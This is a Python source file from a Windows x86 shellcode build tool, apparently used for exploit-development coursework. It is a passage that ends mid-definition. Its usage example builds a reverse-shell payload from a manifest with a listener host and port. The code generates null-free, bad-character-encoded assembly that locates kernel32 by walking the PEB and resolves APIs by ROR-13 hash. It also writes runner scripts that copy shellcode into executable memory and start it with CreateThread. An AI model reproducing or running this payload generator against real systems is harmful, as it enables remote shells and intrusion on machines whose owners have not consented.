"""Assembly build pipeline: manifest -> generated.asm + generated_contract.md.

Usage:
    uv run emitrion emitrion/manifests/win-x86/revshell.yaml \
        --lhost 192.168.1.116 --lport 9001 --out emitter_out/
"""
from __future__ import annotations

import argparse
import sys

from emitrion.strings import emit_push, to_dwords

from .api_database import API_DATABASE, MODULE_LOAD_ORDER
from .api_emitter import emit_getprocaddress_resolution, emit_module_resolution
from .arch import Arch, TargetOS
from .build_common import (
    BuildResult,
    _apply_config_overrides,
    _assemble_aligned,
    _build_timestamp,
    _bytes_to_c,
    _bytes_to_hex_str,
    _bytes_to_py,
    _check_badchars,
    _generate_xor_wrapper,
    _get_nasm_version,
    _load_template,
    _merge_template_requirements,
    _resolve_lhost,
    _strip_comments,  # noqa: F401 - compatibility re-export for build consumers
    _to_keystone,
    _to_nasm,  # noqa: F401 - compatibility re-export for build consumers
    _write_text,  # noqa: F401 - compatibility re-export for build consumers
    serialize_stack_layout,
    write_outputs,
)
from .checkpoints import generate_checkpoints_json
from .doc_gen import emit_full_contract_md
from .payload_templates.base import PayloadTemplate, TemplateConfig
from .schema import CANONICAL_TEMPLATES, Manifest
from .schema import load as load_manifest
from .stack_alloc import StackLayout, build_layout
from .string_emitter import emit_all_strings
from .structure_emitter import emit_all_structures

# ---------------------------------------------------------------------------
# Framework stubs - PEB-walk and export-resolution routines.
#
# Layout is null-free: callees are placed before callers so that every
# `call` instruction uses a negative (backward) relative offset whose
# upper bytes are 0xFF, never 0x00.  The entry point uses a two-hop
# `jmp near` trampoline to skip past the stubs and reach `main`.
# Near jumps use a 4-byte displacement (0xE9 rel32) which tolerates
# large framework stubs produced by aggressive badchar encoding.
# ---------------------------------------------------------------------------

def _emit_framework_stubs_part1a(badchars: set[int], compact: bool = False) -> str:
    """Generate Part 1a stubs (PEB walk + kernel32 find) with badchar-safe encoding.

    Part 1a of the framework stubs (PEB walk, kernel32 find).
    In compact mode, uses the third InInitializationOrderModuleList entry
    instead of comparing unicode characters.
    """
    from .encode import (
        _disp_has_badchar,
        safe_cmp_word,
        safe_mem_load,
        safe_sub_imm,
    )
    lines: list[str] = []

    if compact:
        # Compact kernel32 finder: PEB -> Ldr -> InInitOrder, third entry.
        # The third module in InInitializationOrderModuleList is kernel32 on
        # Windows XP through Windows 11.
        lines.append("find_module:")
        lines.append("    xor ecx, ecx")
        if not _disp_has_badchar(0x30, badchars):
            lines.append("    mov eax, fs:[ecx + 0x30]")
        else:
            from .encode import encode_dword
            lines.extend(encode_dword(0x30, badchars, "edx"))
            lines.append("    add edx, ecx")
            lines.append("    mov eax, fs:[edx]")
        lines.extend(safe_mem_load("eax", "eax", 0x0c, badchars, tmp="edx"))
        lines.extend(safe_mem_load("eax", "eax", 0x1c, badchars, tmp="edx"))
        # First entry: ntdll.dll, follow Flink
        lines.append("    mov  eax, [eax]")
        # Second entry: kernelbase.dll, follow Flink
        lines.append("    mov  eax, [eax]")
        # Third entry: kernel32.dll, extract base address
        lines.extend(safe_mem_load("ebx", "eax", 0x08, badchars, tmp="edx"))
        lines.append("    ret")
        return "\n".join(lines)

    # -- Normal mode: full PEB walk with unicode char comparisons --

    # get_first_ldr_entry: PEB -> Ldr -> InInitializationOrderModuleList
    lines.append("get_first_ldr_entry:")
    lines.append("    xor ecx, ecx")
    if not _disp_has_badchar(0x30, badchars):
        lines.append("    mov eax, fs:[ecx + 0x30]")
    else:
        from .encode import encode_dword
        lines.extend(encode_dword(0x30, badchars, "edx"))
        lines.append("    add edx, ecx")
        lines.append("    mov eax, fs:[edx]")
    lines.extend(safe_mem_load("eax", "eax", 0x0c, badchars, tmp="edx"))
    lines.extend(safe_mem_load("eax", "eax", 0x1c, badchars, tmp="edx"))
    # EAX holds the pointer being adjusted; result returned via RET. No register
    # other than EAX is live here and the arithmetic flags are dead (RET next).
    lines.extend(safe_sub_imm("eax", 0x10, badchars, live=frozenset(),
                              flags_needed=frozenset(), tmp="edx"))
    lines.append("    ret")
    lines.append("")

    # find_kernel32_entry: walk InInitOrder looking for KERNEL32.DLL
    lines.append("find_kernel32_entry:")
    lines.extend(safe_mem_load("esi", "eax", 0x30, badchars, tmp="edx"))
    # ESI (name ptr) is reused by the next two compares and EAX (module ptr) is
    # used after the loop, so both are live. Each compare feeds a JNE, which
    # consumes ZF only.
    _cmp_live = frozenset({"eax", "esi"})
    lines.extend(safe_cmp_word("esi", 0, 0x004b, badchars, live=_cmp_live,
                               flags_needed=frozenset({"ZF"}), tmp="edx"))
    lines.append("    jne next")
    lines.extend(safe_cmp_word("esi", 2, 0x0045, badchars, live=_cmp_live,
                               flags_needed=frozenset({"ZF"}), tmp="edx"))
    lines.append("    jne next")
    lines.extend(safe_cmp_word("esi", 12, 0x0033, badchars, live=_cmp_live,
                               flags_needed=frozenset({"ZF"}), tmp="edx"))
    lines.append("    jne next")
    lines.extend(safe_mem_load("ebx", "eax", 0x18, badchars, tmp="edx"))
    lines.append("    ret")
    lines.append("")

    # next: advance to next module in list
    lines.append("next:")
    lines.extend(safe_mem_load("eax", "eax", 0x10, badchars, tmp="edx"))
    # EAX holds the pointer being adjusted; control falls to JMP, so the
    # arithmetic flags are dead and no other register is live.
    lines.extend(safe_sub_imm("eax", 0x10, badchars, live=frozenset(),
                              flags_needed=frozenset(), tmp="edx"))
    lines.append("    jmp find_kernel32_entry")

    return "\n".join(lines)


def _emit_framework_stubs_part1b(badchars: set[int], compact: bool = False) -> str:
    """Generate Part 1b stubs (export directory/tables + save context).

    Placed after the first trampoline. find_module calls back into Part 1a.
    In compact mode, find_module is already defined in part1a so we skip it here.
    """
    from .encode import safe_mem_load, safe_mem_store
    lines: list[str] = []

    if not compact:
        # find_module: entry point (normal mode only)
        lines.append("find_module:")
        lines.append("    call get_first_ldr_entry")
        lines.append("    jmp find_kernel32_entry")
        lines.append("")

    # get_export_directory: PE header -> export directory RVA
    lines.append("get_export_directory:")
    lines.extend(safe_mem_load("eax", "ebx", 0x3c, badchars, tmp="edx"))
    lines.append("    add eax, ebx")
    lines.extend(safe_mem_load("eax", "eax", 0x78, badchars, tmp="edx"))
    lines.append("    add eax, ebx")
    lines.append("    ret")
    lines.append("")

    # get_export_tables: extract NumberOfNames, AddressOfNames, etc.
    lines.append("get_export_tables:")
    lines.extend(safe_mem_load("ecx", "eax", 0x18, badchars, tmp="edx"))
    lines.extend(safe_mem_load("edi", "eax", 0x20, badchars, tmp="edx"))
    lines.append("    add edi, ebx")
    lines.extend(safe_mem_load("edx", "eax", 0x24, badchars, tmp="ecx"))
    lines.append("    add edx, ebx")
    lines.extend(safe_mem_load("esi", "eax", 0x1c, badchars, tmp="ecx"))
    lines.append("    add esi, ebx")
    lines.append("    ret")
    lines.append("")

    # save_export_context: store to stack frame (negative offsets from ebp)
    lines.append("save_export_context:")
    lines.extend(safe_mem_store("ebp", -0x04, "ebx", badchars, tmp="edx"))
    lines.extend(safe_mem_store("ebp", -0x08, "edi", badchars, tmp="edx"))
    lines.extend(safe_mem_store("ebp", -0x0c, "edx", badchars, tmp="ecx"))
    lines.extend(safe_mem_store("ebp", -0x10, "esi", badchars, tmp="edx"))
    lines.extend(safe_mem_store("ebp", -0x14, "ecx", badchars, tmp="edx"))
    lines.append("    ret")

    return "\n".join(lines)


def _emit_framework_stubs_part2(badchars: set[int], compact: bool = False) -> str:
    """Generate Part 2 stubs (hash computation + export resolution) with badchar-safe encoding."""
    from .encode import safe_mem_load, safe_mem_store, safe_ror_imm
    lines: list[str] = []

    # compute_hash: ROR-13 hash of null-terminated string at ESI
    lines.append("compute_hash:")
    lines.append("    xor eax, eax")
    lines.append("    xor edx, edx")
    lines.append("    cld")
    lines.append("")
    lines.append("hash_loop:")
    lines.append("    lodsb")
    lines.append("    test al, al")
    lines.append("    jz hash_done")
    lines.extend(safe_ror_imm("edx", 0x0d, badchars))
    lines.append("    movzx eax, al")
    lines.append("    add edx, eax")
    lines.append("    jmp hash_loop")
    lines.append("")
    lines.append("hash_done:")
    lines.append("    ret")
    lines.append("")

    # resolve_matched_export: ordinal -> function address
    lines.append("resolve_matched_export:")
    lines.extend(safe_mem_load("edx", "ebp", -0x0c, badchars, tmp="eax"))
    lines.append("    movzx eax, word ptr [edx + ecx*2]")
    lines.extend(safe_mem_load("esi", "ebp", -0x10, badchars, tmp="edx"))
    lines.append("    mov eax, [esi + eax*4]")

    if compact:
        # Compact: skip forwarded-export detection (kernel32/ws2_32 never
        # forward the APIs we resolve). Just add module_base and return.
        lines.extend(safe_mem_load("ecx", "ebp", -0x04, badchars, tmp="edx"))
        lines.append("    add eax, ecx")
        lines.append("    ret")
        lines.append("")
    else:
        lines.append("")
        # --- forwarded export check ---
        # EAX = function RVA.  Re-derive export dir bounds from PE header.
        # [ebp-0x04] = module_base.  PE+0x78 = export dir RVA, PE+0x7C = size.
        # Register plan: push func_rva to free EAX, then ECX = module_base,
        # EDX = PE header VA, ESI/EDI/EAX = scratch for safe_mem_load.
        lines.append("    push eax")
        lines.extend(safe_mem_load("ecx", "ebp", -0x04, badchars, tmp="edx"))
        lines.extend(safe_mem_load("edx", "ecx", 0x3c, badchars, tmp="esi"))
        lines.append("    add edx, ecx")
        # ESI = export_dir_rva
        lines.extend(safe_mem_load("esi", "edx", 0x78, badchars, tmp="eax"))
        # EDI = export_dir_size
        lines.extend(safe_mem_load("edi", "edx", 0x7c, badchars, tmp="eax"))
        lines.append("    add edi, esi")
        lines.append("    pop eax")
        # Lower bound: func_rva < export_dir_rva -> not forwarded
        if 0x3b in badchars:
            lines.append("    push eax")
            lines.append("    sub eax, esi")
            lines.append("    pop eax")
        else:
            lines.append("    cmp eax, esi")
        lines.append("    jb not_forwarded")
        # Upper bound: func_rva < export_dir_end -> forwarded
        if 0x3b in badchars:
            lines.append("    push eax")
            lines.append("    sub eax, edi")
            lines.append("    pop eax")
        else:
            lines.append("    cmp eax, edi")
        lines.append("    jb forwarded_export")
        lines.append("")
        lines.append("not_forwarded:")
        lines.append("    add eax, ecx")
        lines.append("    ret")
        lines.append("")
        lines.append("forwarded_export:")
        lines.append("    int3")
        lines.append("")

    # resolve_export_by_hash: loop through exports comparing hashes
    lines.append("resolve_export_by_hash:")
    lines.extend(safe_mem_store("ebp", -0x18, "eax", badchars, tmp="ecx"))
    lines.append("    xor ecx, ecx")
    lines.append("")
    lines.append("find_export_loop:")
    lines.extend(safe_mem_load("edi", "ebp", -0x08, badchars, tmp="eax"))
    lines.append("    mov eax, [edi + ecx*4]")
    lines.extend(safe_mem_load("edi", "ebp", -0x04, badchars, tmp="esi"))
    lines.append("    add eax, edi")
    lines.append("    mov esi, eax")
    lines.append("    call compute_hash")
    lines.extend(safe_mem_load("eax", "ebp", -0x18, badchars, tmp="edi"))
    # cmp opcode 0x3B may be a badchar; sub sets the same flags and uses 0x2B.
    if 0x3b in badchars:
        lines.append("    sub edx, eax")
    else:
        lines.append("    cmp edx, eax")
    lines.append("    je resolve_matched_export")
    lines.append("")
    lines.append("inc_next:")
    lines.append("    inc ecx")
    lines.extend(safe_mem_load("eax", "ebp", -0x14, badchars, tmp="edi"))
    # cmp ecx, eax would modify flags from ecx and then ecx is needed as the
    # loop counter.  Use edi as scratch to preserve ecx.
    if 0x3b in badchars:
        lines.append("    mov edi, ecx")
        lines.append("    sub edi, eax")
    else:
        lines.append("    cmp ecx, eax")
    lines.append("    jl find_export_loop")
    lines.append("    int3                        ; hash not found")

    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Build result
# ---------------------------------------------------------------------------


# ---------------------------------------------------------------------------
# Internal helpers
# ---------------------------------------------------------------------------


def _emit_stack_reserve(frame_size: int, badchars: set[int]) -> list[str]:
    """Emit badchar-safe 'sub esp, <frame_size>' to reserve stack frame."""
    from .encode import encode_dword
    lines = list(encode_dword(frame_size, badchars, "ecx"))
    lines.append("    sub  esp, ecx")
    return lines


def _dll_load_block(dll: str, manifest: Manifest, layout: StackLayout) -> str:
    """Generate the LoadLibraryA block for a secondary DLL."""
    from .encode import safe_add_imm, safe_call_mem, safe_mem_load, safe_mem_store

    module_slot = layout.slot(dll)
    loadlib_off = -layout.slot("LoadLibraryA").offset
    module_off = -module_slot.offset

    push_result = emit_push(dll, badchars=manifest.badchars)
    cleanup = len(to_dwords(dll)) * 4
    bc = manifest.badchars

    lines = [
        f"; -- Loading {dll} via LoadLibraryA --",
        "",
        push_result.asm,
        f"    push esi                    ; lpLibFileName = &{dll}",
        *safe_call_mem("ebp", loadlib_off, bc),
        *safe_mem_store("ebp", module_off, "eax", bc),
        f"    ; {dll} base",
    ]
    # cdecl cleanup of the pushed DLL-name string. The module base is already
    # stored; only EBP (the frame) must survive, and the flags are dead.
    lines.extend(safe_add_imm("esp", cleanup, bc, live=frozenset({"ebp"}),
                              flags_needed=frozenset(), tmp="ecx"))
    lines.append("    ; pop string from stack")
    lines.append("")
    return "\n".join(lines)


def _generate_test_harness(shellcode_len: int) -> str:
    """Generate a standalone Python test harness for Windows x86 shellcode."""
    return f'''\
#!/usr/bin/env python3
"""Test harness for emitter-generated shellcode.

Copy this file and shellcode.bin to the Windows lab VM, then:
  python test_harness.py

Attach WinDbg before pressing Enter. The shellcode address is printed
so you can set a breakpoint:
  bp <address>
"""
import ctypes
import sys
from pathlib import Path

SHELLCODE_LEN = {shellcode_len}


def main():
    bin_path = Path(__file__).with_name("shellcode.bin")
    if not bin_path.exists():
        print(f"[-] {{bin_path}} not found", file=sys.stderr)
        sys.exit(1)

    shellcode = bytearray(bin_path.read_bytes())
    if len(shellcode) != SHELLCODE_LEN:
        print(
            f"[!] Expected {{SHELLCODE_LEN}} bytes, got {{len(shellcode)}}",
            file=sys.stderr,
        )

    kernel32 = ctypes.windll.kernel32

    kernel32.VirtualAlloc.restype = ctypes.c_void_p
    kernel32.VirtualAlloc.argtypes = [
        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong,
    ]
    kernel32.RtlMoveMemory.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t,
    ]
    kernel32.CreateThread.restype = ctypes.c_void_p
    kernel32.CreateThread.argtypes = [
        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p,
        ctypes.c_void_p, ctypes.c_ulong, ctypes.c_void_p,
    ]
    kernel32.WaitForSingleObject.argtypes = [
        ctypes.c_void_p, ctypes.c_ulong,
    ]

    ptr = kernel32.VirtualAlloc(None, len(shellcode), 0x3000, 0x40)
    if not ptr:
        print("[-] VirtualAlloc failed", file=sys.stderr)
        sys.exit(1)

    buf = (ctypes.c_char * len(shellcode)).from_buffer(shellcode)
    kernel32.RtlMoveMemory(ptr, ctypes.addressof(buf), len(shellcode))

    print(f"[+] Shellcode: {{len(shellcode)}} bytes")
    print(f"[+] Address:   {{ptr:#010x}}")
    print(f"[+] WinDbg:    bp {{ptr:#010x}}")
    print()
    input("... attach WinDbg, then press Enter to execute ...")

    ht = kernel32.CreateThread(None, 0, ptr, None, 0, None)
    if not ht:
        print("[-] CreateThread failed", file=sys.stderr)
        sys.exit(1)

    kernel32.WaitForSingleObject(ht, 0xFFFFFFFF)


if __name__ == "__main__":
    main()
'''


def _extract_configurable_strings(asm: str) -> list[tuple[str, str]]:
    """Extract (label, value) pairs from string comment markers in the assembly.

    Looks for lines like:  ; --- src_path: "\\\\192.168.1.10\\share\\met.exe" (push) ---
    Skips DLL loader strings (advapi_dll, urlmon_dll, etc.) since those
    are fixed and not user-configurable.
    """
    import re
    _DLL_LABELS = {"advapi_dll", "urlmon_dll", "wininet_dll", "ws2_32_dll"}
    pairs: list[tuple[str, str]] = []
    for m in re.finditer(r'; --- (\w+): "(.*?)" \(push\) ---', asm):
        label, value = m.group(1), m.group(2)
        if label not in _DLL_LABELS:
            pairs.append((label, value))
    return pairs


def _generate_debug_runner(asm: str) -> str:
    """Generate a self-contained Python debug script with inline assembly.

    The script assembles the shellcode with keystone on the Windows lab VM,
    allocates RWX memory, prints the address for WinDbg, pauses, then
    executes. The assembly is embedded so it can be edited directly.
    """
    config_strings = _extract_configurable_strings(asm)
    asm = asm.replace(";", "#")
    escaped_asm = asm.replace("\\", "\\\\").replace('"""', '\\"\\"\\"')

    string_ref_lines = ""
    if config_strings:
        string_ref_lines = "\nConfigurable strings (search CODE for the label to find the push block):\n"
        for label, value in config_strings:
            escaped_value = value.replace("\\", "\\\\")
            string_ref_lines += f"  {label}: \"{escaped_value}\"\n"
        string_ref_lines += (
            "\nTo change a string (e.g. IP address in src_path or url):\n"
            "  1. Search this file for '# --- <label>' to find the push block\n"
            "  2. Generate a replacement with strings.py:\n"
            "       python strings.py --string '<new value>' --method push --badchars 00\n"
            "  3. Replace the push instructions between the comment and 'mov esi, esp'\n"
        )

    return f'''\
#!/usr/bin/env python3
"""Debug runner for emitter-generated shellcode.

Copy this file to the Windows lab VM, then:
  python debug_runner.py

The assembly source is embedded below - edit it directly to experiment.
Requires: pip install keystone-engine

This runner assembles 32-bit x86 shellcode. Run it under 32-bit Python.
It allocates and copies the bytes before pausing for the debugger.
Attach WinDbg to this exact python.exe process before pressing Enter.
The allocation remains valid while this Python process is alive.
Use the printed address to set a breakpoint:
  bp <address>
{string_ref_lines}"""
import ctypes
import sys

from keystone import KS_ARCH_X86, KS_MODE_32, Ks

CODE = r"""
{escaped_asm}
"""


def main():
    # Assemble the embedded text only. No shellcode has executed yet.
    ks = Ks(KS_ARCH_X86, KS_MODE_32)
    cleaned = CODE.replace("jmp short ", "jmp ")
    try:
        encoding, count = ks.asm(cleaned)
    except Exception as e:
        print(f"[-] Assembly failed: {{e}}", file=sys.stderr)
        print("[*] Scanning for the failing instruction...", file=sys.stderr)
        all_lines = cleaned.split("\\n")
        accum = []
        for i, ln in enumerate(all_lines):
            accum.append(ln)
            try:
                ks.asm("\\n".join(accum))
            except Exception:
                print(f"    line {{i+1}}: {{ln.strip()!r}}", file=sys.stderr)
                accum.pop()
        sys.exit(1)

    shellcode = bytearray(encoding)

    kernel32 = ctypes.windll.kernel32

    kernel32.VirtualAlloc.restype = ctypes.c_void_p
    kernel32.VirtualAlloc.argtypes = [
        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong,
    ]
    kernel32.RtlMoveMemory.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t,
    ]
    kernel32.CreateThread.restype = ctypes.c_void_p
    kernel32.CreateThread.argtypes = [
        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p,
        ctypes.c_void_p, ctypes.c_ulong, ctypes.c_void_p,
    ]
    kernel32.WaitForSingleObject.argtypes = [
        ctypes.c_void_p, ctypes.c_ulong,
    ]

    # Reserve and commit executable memory in this Python process.
    ptr = kernel32.VirtualAlloc(None, len(shellcode), 0x3000, 0x40)
    if not ptr:
        print("[-] VirtualAlloc failed", file=sys.stderr)
        sys.exit(1)

    # Copy the assembled bytes before the debugger attach window opens.
    buf = (ctypes.c_char * len(shellcode)).from_buffer(shellcode)
    kernel32.RtlMoveMemory(ptr, ctypes.addressof(buf), len(shellcode))

    print(f"[+] Instructions: {{count}}")
    print(f"[+] Shellcode:    {{len(shellcode)}} bytes")
    print(f"[+] Address:      {{ptr:#010x}}")
    print(f"[+] WinDbg:       bp {{ptr:#010x}}")
    print()
    print(f'shellcode = b"' + "".join(f"\\\\x{{b:02x}}" for b in shellcode) + '"')
    print()

    # Load symbol map if present alongside this script.
    import hashlib
    import json
    import pathlib as _pathlib
    _map_path = _pathlib.Path(__file__).with_name("symbols.json")
    if _map_path.exists():
        try:
            _smap = json.loads(_map_path.read_text())
            _expected = _smap.get("binary_sha256", "")
            _actual = hashlib.sha256(shellcode).hexdigest()
            if _expected == _actual:
                print(f"[+] Symbol map loaded ({{len(_smap['symbols'])}} labels)")
                print(f"[+] Save base:    r @$t0 = {{ptr:#010x}}")
                print()
                for _sym in _smap["symbols"]:
                    _off = _sym["offset"]
                    _addr = ptr + _off
                    print(f"    bp {{_addr:#010x}}    ; @$t0+0x{{_off:x}}  {{_sym['name']}}")
                print()
            else:
                print(f"[!] Symbol map stale (sha256 mismatch), skipping")
                print(f"    map:       {{_expected[:16]}}...")
                print(f"    assembled: {{_actual[:16]}}...")
                print()
        except Exception as _e:
            print(f"[!] Could not load symbol map: {{_e}}")
            print()

    # Do not continue until WinDbg is attached to this python.exe instance.
    input("... attach WinDbg, then press Enter to execute ...")

    # Start a new thread at the first byte of the copied shellcode.
    ht = kernel32.CreateThread(None, 0, ptr, None, 0, None)
    if not ht:
        print("[-] CreateThread failed", file=sys.stderr)
        sys.exit(1)

    WAIT_TIMEOUT = 0x00000102
    STILL_ACTIVE = 259
    ret = kernel32.WaitForSingleObject(ht, 0xFFFFFFFF)
    if ret == WAIT_TIMEOUT:
        print("[!] WaitForSingleObject timed out")

    kernel32.GetExitCodeThread.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_ulong)]
    kernel32.GetExitCodeThread.restype = ctypes.c_int
    exit_code = ctypes.c_ulong()
    if kernel32.GetExitCodeThread(ht, ctypes.byref(exit_code)):
        code = exit_code.value
        if code == STILL_ACTIVE:
            print("[*] Thread still running")
        elif code == 0:
            print("[+] Thread exited normally (code 0)")
        elif code == 0xC0000005:
            print(f"[-] Thread crashed: ACCESS_VIOLATION (0x{{code:08X}})")
        elif code == 0xC0000094:
            print(f"[-] Thread crashed: INTEGER_DIVIDE_BY_ZERO (0x{{code:08X}})")
        elif code == 0x80000003:
            print(f"[-] Thread hit breakpoint: STATUS_BREAKPOINT (0x{{code:08X}})")
        elif code >= 0x80000000:
            print(f"[-] Thread terminated with exception 0x{{code:08X}}")
        else:
            print(f"[*] Thread exit code: {{code}} (0x{{code:08X}})")
    else:
        print("[!] GetExitCodeThread failed")


if __name__ == "__main__":
    main()
'''


def _generate_code_snippet(asm: str) -> str:
    """Generate a standalone Python script with Keystone-compatible assembly.

    The script contains the assembly as CODE = r\"\"\"...\"\"\" and can:
    1. Assemble it with Keystone and run the shellcode (default)
    2. Output raw hex with --hex
    3. Output Python bytes with --py
    4. Write a .bin file with --bin FILE
    """
    ks_asm = _to_keystone(asm)
    ks_asm = ks_asm.replace("\\", "\\\\").replace('"""', '\\"\\"\\"')
    return f'''\
#!/usr/bin/env python3
"""Keystone-compatible assembly snippet from the emitter.

Usage on the exam box:
  python code_snippet.py              # assemble + run (attach WinDbg first)
  python code_snippet.py --hex        # print raw hex string
  python code_snippet.py --py         # print Python bytes literal
  python code_snippet.py --bin sc.bin # write raw binary file

Requires: pip install keystone-engine
"""
import argparse
import ctypes
import sys

try:
    from keystone import KS_ARCH_X86, KS_MODE_32, Ks
except ImportError:
    print("[-] keystone-engine not installed.", file=sys.stderr)
    print("    pip install keystone-engine", file=sys.stderr)
    sys.exit(1)

CODE = r"""
{ks_asm}
"""


def assemble(code: str) -> bytes:
    ks = Ks(KS_ARCH_X86, KS_MODE_32)
    encoding, count = ks.asm(code)
    print(f"[+] Assembled {{count}} instructions, {{len(encoding)}} bytes", file=sys.stderr)
    return bytes(encoding)


def main():
    parser = argparse.ArgumentParser(description="Assemble and optionally run shellcode")
    group = parser.add_mutually_exclusive_group()
    group.add_argument("--hex", action="store_true", help="Print hex string to stdout")
    group.add_argument("--py", action="store_true", help="Print Python bytes literal")
    group.add_argument("--bin", metavar="FILE", help="Write raw binary to FILE")
    group.add_argument("--run", action="store_true", default=True, help="Assemble and run (default)")
    args = parser.parse_args()

    try:
        shellcode = assemble(CODE)
    except Exception as e:
        print(f"[-] Assembly failed: {{e}}", file=sys.stderr)
        sys.exit(1)

    if args.hex:
        print("".join(f"\\\\x{{b:02x}}" for b in shellcode))
        return

    if args.py:
        chunks = [shellcode[i:i + 16] for i in range(0, len(shellcode), 16)]
        lines = ['b"' + "".join(f"\\\\x{{b:02x}}" for b in c) + '"' for c in chunks]
        print(f"shellcode = (\\n" + "\\n".join(lines) + f"\\n)\\n# Length: {{len(shellcode)}} bytes")
        return

    if args.bin:
        with open(args.bin, "wb") as f:
            f.write(shellcode)
        print(f"[+] Wrote {{len(shellcode)}} bytes to {{args.bin}}")
        return

    kernel32 = ctypes.windll.kernel32
    kernel32.VirtualAlloc.restype = ctypes.c_void_p
    kernel32.VirtualAlloc.argtypes = [
        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_ulong, ctypes.c_ulong,
    ]
    kernel32.RtlMoveMemory.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t,
    ]
    kernel32.CreateThread.restype = ctypes.c_void_p
    kernel32.CreateThread.argtypes = [
        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p,
        ctypes.c_void_p, ctypes.c_ulong, ctypes.c_void_p,
    ]
    kernel32.WaitForSingleObject.argtypes = [
        ctypes.c_void_p, ctypes.c_ulong,
    ]

    ptr = kernel32.VirtualAlloc(None, len(shellcode), 0x3000, 0x40)
    if not ptr:
        print("[-] VirtualAlloc failed", file=sys.stderr)
        sys.exit(1)

    buf = (ctypes.c_char * len(shellcode)).from_buffer(bytearray(shellcode))
    kernel32.RtlMoveMemory(ptr, ctypes.addressof(buf), len(shellcode))

    print(f"[+] Shellcode: {{len(shellcode)}} bytes")
    print(f"[+] Address:   {{ptr:#010x}}")
    print(f"[+] WinDbg:    bp {{ptr:#010x}}")
    print()
    input("... attach WinDbg, then press Enter to execute ...")

    ht = kernel32.CreateThread(None, 0, ptr, None, 0, None)
    if not ht:
        print("[-] CreateThread failed", file=sys.stderr)
        sys.exit(1)

    kernel32.WaitForSingleObject(ht, 0xFFFFFFFF)


if __name__ == "__main__":
    main()
'''




# ---------------------------------------------------------------------------
# Assembly composition
# ---------------------------------------------------------------------------


def compose_asm(
    manifest: Manifest,
    layout: StackLayout,
    manifest_path: str,
    template: PayloadTemplate | None = None,
    config: TemplateConfig | None = None,
) -> str:
    """Compose the full assembly text from all emitter components."""
    from .encode import safe_mem_store
    config = config or TemplateConfig()
    template_name = type(template).__name__ if template else "none"

    # Push-method strings whose value matches a DLL name are handled inline
    # by _dll_load_block (push + call + cleanup). Non-push strings (mov, xor,
    # etc.) write to their EBP-relative slot and must NOT be skipped, because
    # the workflow payload references them by slot address.
    dll_names = {info.dll for info in MODULE_LOAD_ORDER}
    dll_string_labels = {
        e.label for e in manifest.strings
        if e.value in dll_names and e.method == "push"
    }

    compact = config.compact

    parts: list[str] = [
        "; AUTO-GENERATED by emitter-v1",
        f"; Manifest: {manifest_path}",
        f"; Template: {template_name}",
        f"; Generated: {_build_timestamp()}",
        "",
    ]

    if compact:
        parts += [
            "    _start:",
            "        jmp main",
            "",
            "; -- Framework Stubs (compact) --",
            "",
            _emit_framework_stubs_part1a(config.badchars, compact=True),
            "",
            _emit_framework_stubs_part1b(config.badchars, compact=True),
            "",
            _emit_framework_stubs_part2(config.badchars, compact=True),
            "; -- Main --",
            "",
            "main:",
        ]
    else:
        parts += [
            "    _start:",
            "        jmp _stub_trampoline1",
            "",
            "; -- Framework Stubs --",
            "",
            _emit_framework_stubs_part1a(config.badchars),
            "_stub_trampoline1:",
            "    jmp _stub_trampoline2",
            "",
            _emit_framework_stubs_part1b(config.badchars),
            "_stub_trampoline2:",
            "    jmp main",
            "",
            _emit_framework_stubs_part2(config.badchars),
            "; -- Main --",
            "",
            "; __ALIGNMENT_NOPS__",
            "",
            "main:",
        ]

    parts += [
        "    mov  ebp, esp",
        "    xor  ecx, ecx",
        *_emit_stack_reserve(layout.frame_size, config.badchars),
        "ckpt_stack_ready:",
        "",
        "    ; Bootstrap: find kernel32 via PEB walk",
        "    call find_module",
        "    call get_export_directory",
        "    call get_export_tables",
        "    call save_export_context",
        "",
        "    ; Persist kernel32 base into declared module-base slot",
        *safe_mem_store("ebp", -layout.slot("kernel32.dll").offset, "ebx",
                        config.badchars, tmp="edx"),
        "ckpt_peb_done:",
        "",
    ]

    for mi in MODULE_LOAD_ORDER:
        module_funcs = [n for n in manifest.functions if API_DATABASE[n].module == mi.dll]
        if not module_funcs:
            continue

        if mi.load_via == "LoadLibraryA":
            if "LoadLibraryA" not in manifest.functions:
                raise ValueError(
                    f"Manifest uses APIs from {mi.dll} but does not declare "
                    f"LoadLibraryA. Add LoadLibraryA to the functions list."
                )
            parts.append(_dll_load_block(mi.dll, manifest, layout))

        if mi.load_via == "LoadLibraryA":
            resolution = emit_getprocaddress_resolution(manifest, layout, mi.dll)
        else:
            resolution = emit_module_resolution(manifest, layout, mi.dll)
        if resolution.strip():
            parts.append(resolution)

    parts += [
        "ckpt_api_ready:",
        "",
        "; -- String Construction --",
        "",
    ]
    str_asm = emit_all_strings(manifest, layout, skip_labels=dll_string_labels)
    if str_asm.strip():
        parts.append(str_asm)
    else:
        parts += ["; (no strings)", ""]

    parts += [
        "ckpt_strings_done:",
        "",
        "; -- Structure Initialization --",
        "",
    ]
    struct_asm = emit_all_structures(manifest, layout)
    if struct_asm.strip():
        parts.append(struct_asm)
    else:
        parts += ["; (no structures)", ""]

    parts += [
        "ckpt_structs_done:",
        "",
        "; -- Payload --",
        "",
    ]
    if template is not None:
        parts.append(template.emit(layout, config))
    else:
        parts += ["; (no template - insert payload assembly here)", ""]

    from .workflow.reference import WorkflowTemplate
    is_legacy = template is not None and not isinstance(template, WorkflowTemplate)
    if is_legacy and "ExitProcess" in manifest.functions:
        from .encode import safe_call_mem
        ep_off = -layout.slot("ExitProcess").offset
        parts += [
            "; -- Clean Exit --",
            "    xor  eax, eax",
            "    push eax                    ; uExitCode = 0",
            *safe_call_mem("ebp", ep_off, config.badchars),
            "",
        ]

    if not compact:
        parts += [
            "hang:",
            "    jmp hang",
            "",
        ]

    return "\n".join(parts)


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------


def build(
    manifest_path: str,
